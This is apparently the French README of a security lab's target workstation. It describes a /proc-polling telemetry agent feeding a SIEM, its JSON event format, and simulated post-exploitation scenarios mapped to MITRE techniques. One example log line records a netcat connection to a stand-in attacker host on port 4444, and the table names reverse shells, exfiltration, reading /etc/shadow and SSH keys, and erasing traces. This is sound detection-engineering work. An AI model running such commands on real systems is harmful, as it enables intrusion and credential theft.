# Poste observé (`poste_default`)

Poste de travail Linux ordinaire, supposé déjà compromis. Il sert à produire de
la matière de télémétrie hôte pour le SIEM : exécution de processus et
connexions sortantes, là où les cibles SSH et web ne donnent que des logs
d'authentification et d'accès.

## L'agent

Un agent léger (`agent.py`) tourne comme processus principal du conteneur. Il
sonde `/proc` et écrit une ligne JSON par évènement dans
`/var/log/lab/poste/agent.jsonl` (vu par le SIEM sous `/var/log/lab/`, voir
`contracts/lab.md`). La logique pure (diff de processus, lecture de
`/proc/net/tcp`) vit dans `lib/poste_agent.py` et `lib/host_telemetry.py`, et
elle est testée ; l'agent n'ajoute que la lecture réelle de `/proc` et la
boucle de sondage, vérifiées par `tests/integration_test.sh`.

L'agent sonde toutes les 0,2 s. Pour ne pas manquer les connexions courtes
(beacon, téléchargement) qui s'ouvrent et se ferment entre deux sondages, il
retient aussi les sockets en cours de fermeture ou récemment fermés
(`FIN_WAIT`, `TIME_WAIT`, `CLOSE_WAIT`), qui persistent assez longtemps pour être
vus au sondage suivant. Le processus qui lance la connexion est de toute façon
toujours journalisé.

### Pourquoi pas `auditd`

On a envisagé de remplacer l'agent par sondage par `auditd` (audit au niveau des
appels système). Décision : non adopté. Le sous-système d'audit du noyau est
global à l'hôte et n'est pas cloisonné par conteneur ; faire tourner `auditd`
dans la cible imposerait le mode privilégié et interférerait avec l'audit de la
machine hôte, ce qui casserait l'isolation du labo. L'agent par sondage, durci
comme ci-dessus, couvre le besoin (processus et connexions, y compris brèves)
tout en restant simple, testable et sans privilège.

## Format de `agent.jsonl` (validé par le domaine A)

Une ligne JSON par évènement. Le format est décrit dans `contracts/lab.md`
(section « Télémétrie de `cible-poste` »). Si la cible passe à `auditd`, de
nouveaux champs peuvent s'ajouter : à revoir alors avec le domaine A.

Champs communs : `type`, `timestamp_ms` (epoch ms UTC), `host`.

Processus (`new_process`) :

```json
{"type":"new_process","timestamp_ms":1760000000000,"host":"cible-poste","pid":4242,"ppid":1,"user":"victime","exe":"/bin/nc","cmdline":"nc attaquant 4444 -w 3"}
```

Connexion sortante (`outbound_conn`) :

```json
{"type":"outbound_conn","timestamp_ms":1760000000500,"host":"cible-poste","pid":4242,"proc":"nc","dest_ip":"10.10.0.66","dest_port":4444,"proto":"tcp"}
```

## Scénarios de post-exploitation

Lancés sur le poste (`runs_on: cible-poste`), ils simulent l'activité d'un
attaquant qui a déjà un pied sur la machine. Bénins et confinés au réseau isolé :
ils n'atteignent jamais que la machine attaquante, qui écoute via `attacker/sink.py`.

| Scénario | MITRE | Produit |
|---|---|---|
| `host_recon` | T1082 | `new_process` (id, uname, cat /etc/passwd…) |
| `network_discovery` | T1016 | `new_process` (ip, ss, voisins ARP, resolv.conf) |
| `credential_access` | T1552.001 | `new_process` (/etc/shadow, clés SSH, historique) |
| `privilege_escalation` | T1548.001 | `new_process` (SUID, sudo -l, sudoers) |
| `suspicious_download` | T1105 | `new_process` (curl, chmod) |
| `reverse_shell` | T1059.004 | `outbound_conn` vers l'attaquant (nc) |
| `lateral_movement` | T1021.004 | `outbound_conn` (tentative SSH vers un autre hôte) |
| `c2_beacon` | T1071.001 | `outbound_conn` répétées (beaconing HTTP) |
| `data_exfil` | T1048.003 | `outbound_conn` (nc, fausse archive) |
| `defense_evasion` | T1070.003 | `new_process` (truncate, shred, touch sur un bac à sable) |
| `persistence_cron` | T1053.003 | `new_process` (crontab) |

Les scripts sont dans `postex/`. Chaque faux mot de passe est factice et réservé
au labo.
